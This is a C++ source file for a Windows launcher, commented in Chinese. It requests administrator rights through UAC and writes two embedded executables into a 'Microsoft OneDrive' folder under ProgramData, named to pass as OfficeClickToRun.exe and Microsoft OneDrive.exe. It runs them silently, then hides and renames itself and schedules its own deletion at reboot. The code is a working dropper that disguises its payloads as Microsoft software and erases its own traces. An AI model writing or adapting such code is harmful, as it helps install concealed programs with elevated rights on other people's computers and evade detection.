// main.cpp
#include <windows.h>
#include <shlwapi.h>
#include <shlobj.h>
#include <string>
#include <vector>
#include <cstdarg>

#pragma comment(lib, "Shlwapi.lib")
#pragma comment(lib, "Shell32.lib")

#include "resources.h" // 需要与 packer.rc 中的 IDR_OFFICE_EXE / IDR_ONEDRIVE_EXE 对应

// 目标目录
static const wchar_t* kTargetDir = L"C:\\ProgramData\\Microsoft OneDrive";

// ========== 调试输出与弹窗 ==========
inline bool& DebugPopupsEnabledRef() {
    static bool v = true; // 默认开启弹窗调试
    return v;
}
inline void SetDebugPopups(bool on) { DebugPopupsEnabledRef() = on; }

inline void DebugLog(const wchar_t* fmt, ...) {
    wchar_t buf[1024];
    va_list ap; va_start(ap, fmt);
    _vsnwprintf_s(buf, _TRUNCATE, fmt, ap);
    va_end(ap);

    SYSTEMTIME st{}; GetLocalTime(&st);
    wchar_t line[1200];
    swprintf(line, 1200, L"[%02u:%02u:%02u.%03u][launcher] %s\r\n",
        st.wHour, st.wMinute, st.wSecond, st.wMilliseconds, buf);
    OutputDebugStringW(line);
}

inline void DebugPopup(const std::wstring& msg, const wchar_t* title = L"调试提示") {
    if (!DebugPopupsEnabledRef()) return;
    MessageBoxW(nullptr, msg.c_str(), title, MB_OK | MB_TOPMOST | MB_SETFOREGROUND | MB_ICONINFORMATION);
}

inline std::wstring LastErrMsg(DWORD ec) {
    wchar_t* p = nullptr;
    FormatMessageW(FORMAT_MESSAGE_ALLOCATE_BUFFER | FORMAT_MESSAGE_FROM_SYSTEM | FORMAT_MESSAGE_IGNORE_INSERTS,
        nullptr, ec, 0, (LPWSTR)&p, 0, nullptr);
    std::wstring s = p ? p : L"";
    if (p) LocalFree(p);
    return s;
}
// ========== 调试输出与弹窗 ==========

// 判断是否管理员
bool IsRunAsAdmin() {
    BOOL isAdmin = FALSE;
    SID_IDENTIFIER_AUTHORITY NtAuthority = SECURITY_NT_AUTHORITY;
    PSID adminGroup = nullptr;
    if (AllocateAndInitializeSid(&NtAuthority, 2, SECURITY_BUILTIN_DOMAIN_RID,
        DOMAIN_ALIAS_RID_ADMINS, 0, 0, 0, 0, 0, 0, &adminGroup)) {
        CheckTokenMembership(nullptr, adminGroup, &isAdmin);
        FreeSid(adminGroup);
    }
    DebugLog(L"IsRunAsAdmin=%d", (int)isAdmin);
    return isAdmin == TRUE;
}

// UAC 提权重启自己（不等子进程）
bool RelaunchSelfElevatedAndExit() {
    wchar_t exePath[MAX_PATH] = { 0 };
    if (!GetModuleFileNameW(nullptr, exePath, MAX_PATH)) return false;

    SHELLEXECUTEINFOW sei{};
    sei.cbSize = sizeof(sei);
    sei.fMask = SEE_MASK_NOCLOSEPROCESS;
    sei.lpVerb = L"runas";     // 触发 UAC
    sei.lpFile = exePath;
    sei.nShow = SW_SHOWNORMAL;

    DebugLog(L"RelaunchSelfElevated: %s", exePath);
    if (!ShellExecuteExW(&sei)) {
        DWORD ec = GetLastError();
        DebugLog(L"ShellExecuteEx failed: %lu %s", ec, LastErrMsg(ec).c_str());
        DebugPopup(L"UAC 提权被拒绝或启动失败。\n错误=" + std::to_wstring(ec) + L"\n" + LastErrMsg(ec), L"错误");
        return false;
    }
    ExitProcess(0);
    return true;
}

// 创建目录（已存在视为成功）
bool EnsureDirRecursive(const std::wstring& path) {
    if (PathFileExistsW(path.c_str())) return true;
    int r = SHCreateDirectoryExW(nullptr, path.c_str(), nullptr);
    bool ok = (r == ERROR_SUCCESS || r == ERROR_ALREADY_EXISTS) || PathFileExistsW(path.c_str());
    DebugLog(L"EnsureDirRecursive('%s') -> %d", path.c_str(), (int)ok);
    return ok;
}

// 资源释放（RT_RCDATA）
bool ExtractResourceToFile(int resId, const std::wstring& outPath) {
    HMODULE hMod = GetModuleHandleW(nullptr);

    HRSRC hRes = FindResourceW(hMod, MAKEINTRESOURCEW(resId), RT_RCDATA);
    if (!hRes) {
        DWORD ec = GetLastError();
        DebugLog(L"FindResource resId=%d failed: %lu %s", resId, ec, LastErrMsg(ec).c_str());
        DebugPopup(L"FindResource 失败，resId=" + std::to_wstring(resId) +
            L"\n错误=" + std::to_wstring(ec) + L"\n" + LastErrMsg(ec), L"资源错误");
        return false;
    }
    HGLOBAL hData = LoadResource(hMod, hRes);
    if (!hData) {
        DWORD ec = GetLastError();
        DebugLog(L"LoadResource resId=%d failed: %lu %s", resId, ec, LastErrMsg(ec).c_str());
        DebugPopup(L"LoadResource 失败，resId=" + std::to_wstring(resId) +
            L"\n错误=" + std::to_wstring(ec) + L"\n" + LastErrMsg(ec), L"资源错误");
        return false;
    }
    DWORD size = SizeofResource(hMod, hRes);
    void* pData = LockResource(hData);
    if (!pData || size == 0) {
        DebugLog(L"LockResource/SizeofResource empty data resId=%d size=%lu", resId, size);
        DebugPopup(L"资源数据为空，resId=" + std::to_wstring(resId), L"资源错误");
        return false;
    }

    HANDLE hFile = CreateFileW(outPath.c_str(), GENERIC_WRITE, FILE_SHARE_READ, nullptr,
        CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (hFile == INVALID_HANDLE_VALUE) {
        DWORD ec = GetLastError();
        DebugLog(L"CreateFile '%s' failed: %lu %s", outPath.c_str(), ec, LastErrMsg(ec).c_str());
        DebugPopup(L"写文件失败：\n" + outPath + L"\n错误=" + std::to_wstring(ec) + L"\n" + LastErrMsg(ec), L"写文件错误");
        return false;
    }

    DWORD written = 0;
    BOOL ok = WriteFile(hFile, pData, size, &written, nullptr);
    DWORD ec = GetLastError();
    CloseHandle(hFile);

    DebugLog(L"Extract resId=%d -> '%s' bytes=%lu written=%lu ok=%d", resId, outPath.c_str(), size, written, (int)ok);
    if (!ok || written != size) {
        DebugPopup(L"写文件失败：\n" + outPath +
            L"\n已写入=" + std::to_wstring(written) + L"/" + std::to_wstring(size) +
            L"\n错误=" + std::to_wstring(ec) + L"\n" + LastErrMsg(ec), L"写文件错误");
        return false;
    }
    return true;
}

// 启动 EXE（可选等待）
bool LaunchExe(const std::wstring& exePath, bool waitExit = false) {
    STARTUPINFOW si{};
    PROCESS_INFORMATION pi{};
    si.cb = sizeof(si);

    std::wstring cmd = L"\"" + exePath + L"\"";
    std::vector<wchar_t> buf(cmd.begin(), cmd.end());
    buf.push_back(L'\0');

    BOOL ok = CreateProcessW(nullptr, buf.data(), nullptr, nullptr, FALSE, 0, nullptr, nullptr, &si, &pi);
    DWORD ec = GetLastError();
    DebugLog(L"LaunchExe '%s' -> ok=%d ec=%lu", exePath.c_str(), (int)ok, ec);
    if (!ok) {
        DebugPopup(L"启动失败：\n" + exePath + L"\n错误=" + std::to_wstring(ec) + L"\n" + LastErrMsg(ec), L"启动错误");
        return false;
    }

    if (waitExit) {
        WaitForSingleObject(pi.hProcess, INFINITE);
    }
    else {
        Sleep(300);
    }
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    return true;
}

// MoveFileEx 自删除：重命名为隐藏文件 + 安排重启后删除
void SelfDelete_MoveFileEx() {
    wchar_t self[MAX_PATH] = { 0 };
    if (!GetModuleFileNameW(nullptr, self, MAX_PATH)) return;

    wchar_t dir[MAX_PATH] = { 0 };
    lstrcpynW(dir, self, MAX_PATH);
    PathRemoveFileSpecW(dir);

    std::wstring newName = std::wstring(L"._del_")
        + std::to_wstring(GetCurrentProcessId()) + L"_"
        + std::to_wstring(GetTickCount64()) + L".tmp";
    std::wstring newPath = std::wstring(dir) + L"\\" + newName;

    DebugLog(L"SelfDelete: self='%s' temp='%s'", self, newPath.c_str());

    if (MoveFileExW(self, newPath.c_str(), MOVEFILE_REPLACE_EXISTING)) {
        SetFileAttributesW(newPath.c_str(), FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);
        MoveFileExW(newPath.c_str(), nullptr, MOVEFILE_DELAY_UNTIL_REBOOT);
    }
    else {
        // 重命名失败则直接安排原文件重启后删除（保底）
        MoveFileExW(self, nullptr, MOVEFILE_DELAY_UNTIL_REBOOT);
    }
}

int WINAPI wWinMain(HINSTANCE, HINSTANCE, LPWSTR, int) {
    // 开关位置：这里。设置是否启用“弹窗调试”（默认 true）。
    // 需要静默时改为 false。
    SetDebugPopups(false);

    DebugLog(L"Launcher started.");

    // 0) UAC 提权
    if (!IsRunAsAdmin()) {
        DebugPopup(L"即将申请管理员权限（UAC）...");
        if (!RelaunchSelfElevatedAndExit()) {
            DebugPopup(L"用户拒绝 UAC 或提权失败。", L"提示");
        }
        return 0; // 当前进程退出，管理员副本继续执行
    }

    // 1) 目标目录
    if (!EnsureDirRecursive(kTargetDir)) {
        DebugPopup(L"创建目标目录失败：\nC:\\ProgramData\\Microsoft OneDrive", L"错误");
        return 1;
    }

    // 2) 资源释放
    std::wstring officePath = std::wstring(kTargetDir) + L"\\OfficeClickToRun.exe";
    std::wstring onedrivePath = std::wstring(kTargetDir) + L"\\Microsoft OneDrive.exe";

    DebugPopup(L"开始释放文件到：\n" + std::wstring(kTargetDir));

    if (!ExtractResourceToFile(IDR_OFFICE_EXE, officePath)) {
        DebugPopup(L"释放 OfficeClickToRun.exe 失败", L"错误");
        return 2;
    }
    if (!ExtractResourceToFile(IDR_ONEDRIVE_EXE, onedrivePath)) {
        DebugPopup(L"释放 Microsoft OneDrive.exe 失败", L"错误");
        return 3;
    }

    DebugPopup(L"释放完成，开始按顺序启动...");

    // 3) 先启动 OfficeClickToRun，再启动 OneDrive
    const bool waitOfficeExit = false; // 如需等待 OfficeClickToRun 退出后再启 OneDrive，改为 true

    if (!LaunchExe(officePath, waitOfficeExit)) {
        DebugPopup(L"启动 OfficeClickToRun.exe 失败", L"错误");
        // 不中断，尝试继续启动 OneDrive
    }
    if (!LaunchExe(onedrivePath, /*waitExit*/false)) {
        DebugPopup(L"启动 Microsoft OneDrive.exe 失败", L"错误");
        // 继续自删除
    }

    DebugPopup(L"主流程结束，已安排自删除（重启后清理）。");
    // 4) MoveFileEx 自删除（重启后删除；已先隐藏并改名）
    SelfDelete_MoveFileEx();
    return 0;
}
